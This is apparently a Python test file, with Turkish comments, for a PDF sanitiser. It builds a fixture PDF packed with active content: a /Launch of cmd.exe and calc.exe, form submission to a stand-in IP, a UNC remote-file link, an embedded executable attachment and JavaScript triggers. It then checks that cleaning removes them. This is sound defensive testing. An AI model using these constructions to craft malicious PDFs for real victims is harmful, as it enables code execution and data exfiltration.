"""M-05: "Meta veriyi temizle" PDF'teki etkin içeriği bırakıyordu (GUVENLIK_DENETIM_RAPORU.md).

Yalnız belge düzeyi JavaScript'i ve açılış JavaScript'i siliniyordu. Açılışta program çalıştıran
`/Launch`, form verisini dışarı gönderen `/SubmitForm`, başka dosyayı (UNC dahil) açan `/GoToR`,
`/Next` zincirindeki eylemler, sayfa ve not düzeyi tetikleyiciler (`/AA`), yer imlerindeki
eylemler, dosya eki notları, küçük resimler (`/Thumb`, eski içeriği gösterebilir) ve resimlerin
kendi meta verisi kalıyordu. Web bağlantıları (http, https, mailto) görünür içeriktir, kalır.
"""

from __future__ import annotations

from pathlib import Path

import pikepdf

from tests.fixtures import make_fixtures as fx
from toolia.core import security

N = pikepdf.Name
D = pikepdf.Dictionary
ACTIVE = {"/JavaScript", "/Launch", "/SubmitForm", "/ImportData", "/GoToR", "/GoToE",
          "/Rendition"}


def _action(kind: str, **kw) -> pikepdf.Dictionary:
    return D(Type=N.Action, S=N(kind), **kw)


def _link(pdf: pikepdf.Pdf, action: pikepdf.Dictionary) -> pikepdf.Object:
    return pdf.make_indirect(D(Type=N.Annot, Subtype=N.Link, Rect=[0, 0, 50, 50], A=action))


def _active_pdf(path: Path) -> Path:
    fx.numbered(path, 2, with_toc=False)
    with pikepdf.open(path, allow_overwriting_input=True) as pdf:
        page = pdf.pages[0].obj
        pdf.Root.OpenAction = _action("/Launch", F=pikepdf.String("cmd.exe"))
        page.AA = D(O=_action("/JavaScript", JS=pikepdf.String("app.alert('sayfa')")))
        page.Thumb = pdf.make_stream(b"eski-kucuk-resim")
        goto_then_submit = _action("/GoTo", D=[pdf.pages[1].obj, N.Fit],
                                   Next=_action("/SubmitForm",
                                                F=D(FS=N.URL, F=pikepdf.String(
                                                    "http://192.0.2.1/topla"))))
        attach = pdf.make_indirect(D(
            Type=N.Annot, Subtype=N.FileAttachment, Rect=[60, 0, 80, 20],
            FS=D(Type=N.Filespec, F=pikepdf.String("ek.exe"),
                 EF=D(F=pdf.make_stream(b"MZ gizli ek")))))
        widget_aa = pdf.make_indirect(D(Type=N.Annot, Subtype=N.Widget, Rect=[0, 60, 50, 80],
                                        FT=N.Tx, T=pikepdf.String("ad"),
                                        AA=D(K=_action("/JavaScript",
                                                       JS=pikepdf.String("app.alert('alan')")))))
        page.Annots = pdf.make_indirect(pikepdf.Array([
            _link(pdf, _action("/URI", URI=pikepdf.String("https://ornek.example/belge"))),
            _link(pdf, _action("/URI", URI=pikepdf.String("file://sunucu/pay/x.pdf"))),
            _link(pdf, _action("/GoToR", F=pikepdf.String("//sunucu/pay/b.pdf"), D=[0, N.Fit])),
            _link(pdf, _action("/Launch", F=pikepdf.String("calc.exe"))),
            _link(pdf, goto_then_submit),
            attach,
            widget_aa,
        ]))
        pdf.Root.AcroForm = D(Fields=[widget_aa], XFA=pdf.make_stream(b"<xdp/>"))
        outline = pdf.make_indirect(D(Title=pikepdf.String("Yer imi"),
                                      A=_action("/JavaScript", JS=pikepdf.String("x"))))
        outline.Parent = pdf.make_indirect(D(Type=N.Outlines, First=outline, Last=outline,
                                             Count=1))
        pdf.Root.Outlines = outline.Parent
        image = pdf.make_stream(b"\xff\x00\x00", Type=N.XObject, Subtype=N.Image, Width=1,
                                Height=1, ColorSpace=N.DeviceRGB, BitsPerComponent=8)
        image.Metadata = pdf.make_stream(b"<x:xmpmeta>Gizli Kamera</x:xmpmeta>")
        resources = page.get("/Resources") or D()
        xobjects = resources.get("/XObject") or D()
        xobjects.Gizli = image
        resources.XObject = xobjects
        page.Resources = resources
        pdf.save(path)
    return path


def _walk(obj, seen: set, found: list) -> None:
    if isinstance(obj, pikepdf.Object) and obj.is_indirect:
        if obj.objgen in seen:
            return
        seen.add(obj.objgen)
    if isinstance(obj, pikepdf.Array):
        for item in obj:
            _walk(item, seen, found)
    elif isinstance(obj, pikepdf.Dictionary | pikepdf.Stream):
        found.append(obj)
        for key in obj.keys():  # noqa: SIM118
            _walk(obj[key], seen, found)


def _dicts(pdf: pikepdf.Pdf) -> list:
    found: list = []
    seen: set = set()
    for obj in pdf.objects:
        _walk(obj, seen, found)
    _walk(pdf.trailer, seen, found)
    return found


def test_m05_clean_removes_active_content_and_keeps_web_links(tmp_path: Path):
    src = _active_pdf(tmp_path / "etkin.pdf")
    out = tmp_path / "temiz.pdf"
    r = security.clean_metadata(src, out)
    with pikepdf.open(out) as pdf:
        dicts = _dicts(pdf)
        kinds = {str(d.get("/S")) for d in dicts if "/S" in d}
        assert not kinds & ACTIVE, kinds
        uris = [str(d.URI) for d in dicts if d.get("/S") == N.URI]
        assert uris == ["https://ornek.example/belge"]  # web bağlantısı kaldı, file: gitti
        assert "/GoTo" in kinds  # sayfa içi bağlantı kaldı, zincirindeki SubmitForm gitti
        for key in ("/AA", "/Thumb", "/Metadata", "/XFA", "/EF", "/PieceInfo"):
            assert not any(key in d for d in dicts), key
        assert not any(d.get("/Subtype") == N.FileAttachment for d in dicts)
        assert "/OpenAction" not in pdf.Root
        assert str(pdf.Root.Outlines.First.Title) == "Yer imi"  # yer imi kaldı, eylemi gitti
    data = out.read_bytes()
    for secret in (b"Gizli Kamera", b"MZ gizli ek", b"calc.exe", b"cmd.exe", b"192.0.2.1",
                   b"sunucu"):
        assert secret not in data, secret
    assert fx.labels(out) == ["Sayfa 1", "Sayfa 2"]
    assert "etkin içerik" in r.notes[0], r.notes


def test_m05_harmless_open_action_is_kept(tmp_path: Path):
    """Belgeyi 2. sayfada açan /OpenAction etkin içerik değildir."""
    src = fx.numbered(tmp_path / "a.pdf", 2, with_toc=False)
    with pikepdf.open(src, allow_overwriting_input=True) as pdf:
        pdf.Root.OpenAction = pikepdf.Array([pdf.pages[1].obj, N.Fit])
        pdf.save(src)
    out = tmp_path / "o.pdf"
    security.clean_metadata(src, out)
    with pikepdf.open(out) as pdf:
        assert "/OpenAction" in pdf.Root


def test_m05_action_cycle_terminates(tmp_path: Path):
    """Kendine dönen /Next zinciri sonsuz döngüye sokmaz."""
    src = fx.numbered(tmp_path / "a.pdf", 1, with_toc=False)
    with pikepdf.open(src, allow_overwriting_input=True) as pdf:
        a = pdf.make_indirect(_action("/GoTo", D=[pdf.pages[0].obj, N.Fit]))
        b = pdf.make_indirect(_action("/Launch", F=pikepdf.String("calc.exe"), Next=a))
        a.Next = b
        pdf.pages[0].obj.Annots = pikepdf.Array([_link(pdf, a)])
        pdf.save(src)
    out = tmp_path / "o.pdf"
    security.clean_metadata(src, out)
    assert b"calc.exe" not in out.read_bytes()
